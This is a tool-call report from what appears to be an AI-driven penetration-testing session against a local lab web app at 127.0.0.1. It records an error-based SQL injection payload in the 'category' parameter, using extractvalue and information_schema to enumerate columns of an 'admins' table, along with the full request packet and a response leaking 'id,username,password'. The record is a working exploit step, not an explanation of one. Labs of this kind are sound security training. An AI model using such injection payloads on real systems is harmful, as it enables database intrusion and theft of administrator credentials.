# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MqCYFEsGD9kc94S0wNlD2K4JFZ
- **Identifier**: err_admin_cols

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
query:
    category: Tech' AND extractvalue(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='admins')))-- -
redirect-times: 3
regexp-match: XPATH|Error
runtime_id: bf44fd06-4741-4fa4-a3cf-4507cdafe666
timeout: 10
url: http://127.0.0.1:32838/
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 1380,
  "duration_ms": 13,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "XPATH|Error",
  "regexp_match_count": 2,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32838/
[info] request packet (343 bytes):
GET /?category=Tech%27+AND+extractvalue%281%2Cconcat%280x7e%2C%28SELECT+group_concat%28column_name%29+FROM+information_schema.columns+WHERE+table_name%3D%27admins%27%29%29%29--+- HTTP/1.1
Host: 127.0.0.1:32838
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.1 200 OK (body size: 1380)
[info] response packet (1579 bytes):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 19:59:19 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1380


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option>        </select>
    </form>

    Error in query: XPATH syntax error: '~id,username,password'
[info] [form-endpoint hint] This response contains form-submit JS (URLSearchParams / x-www-form-urlencoded). The endpoint likely expects FORM-ENCODED bodies, NOT JSON. Use post-params instead of a JSON body.
[info] searching regexp pattern: XPATH|Error
[info] regexp match:
  37 | <option value='Health' >Health</option>        </select>
  38 |     </form>
  39 | 
  40 >     Error in query: XPATH syntax error: '~id,username,password'
            ^~~~~~                                                    

[info] regexp match:
  37 | <option value='Health' >Health</option>        </select>
  38 |     </form>
  39 | 
  40 >     Error in query: XPATH syntax error: '~id,username,password'
                            ^~~~~~                                    



ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/41_session_20261201_bf44f/task_react-http12700132838it_is_hard_to_s-3MqCIpgj/tool_calls/28_do_http_request_err_admin_cols/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/41_session_20261201_bf44f/task_react-http12700132838it_is_hard_to_s-3MqCIpgj/tool_calls/28_do_http_request_err_admin_cols/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/41_session_20261201_bf44f/task_react-http12700132838it_is_hard_to_s-3MqCIpgj/tool_calls/28_do_http_request_err_admin_cols/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/41_session_20261201_bf44f/task_react-http12700132838it_is_hard_to_s-3MqCIpgj/tool_calls/28_do_http_request_err_admin_cols/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/41_session_20261201_bf44f/task_react-http12700132838it_is_hard_to_s-3MqCIpgj/tool_calls/28_do_http_request_err_admin_cols/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/41_session_20261201_bf44f/task_react-http12700132838it_is_hard_to_s-3MqCIpgj/tool_calls/28_do_http_request_err_admin_cols/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/41_session_20261201_bf44f/task_react-http12700132838it_is_hard_to_s-3MqCIpgj/tool_calls/28_do_http_request_err_admin_cols/manifest.json)
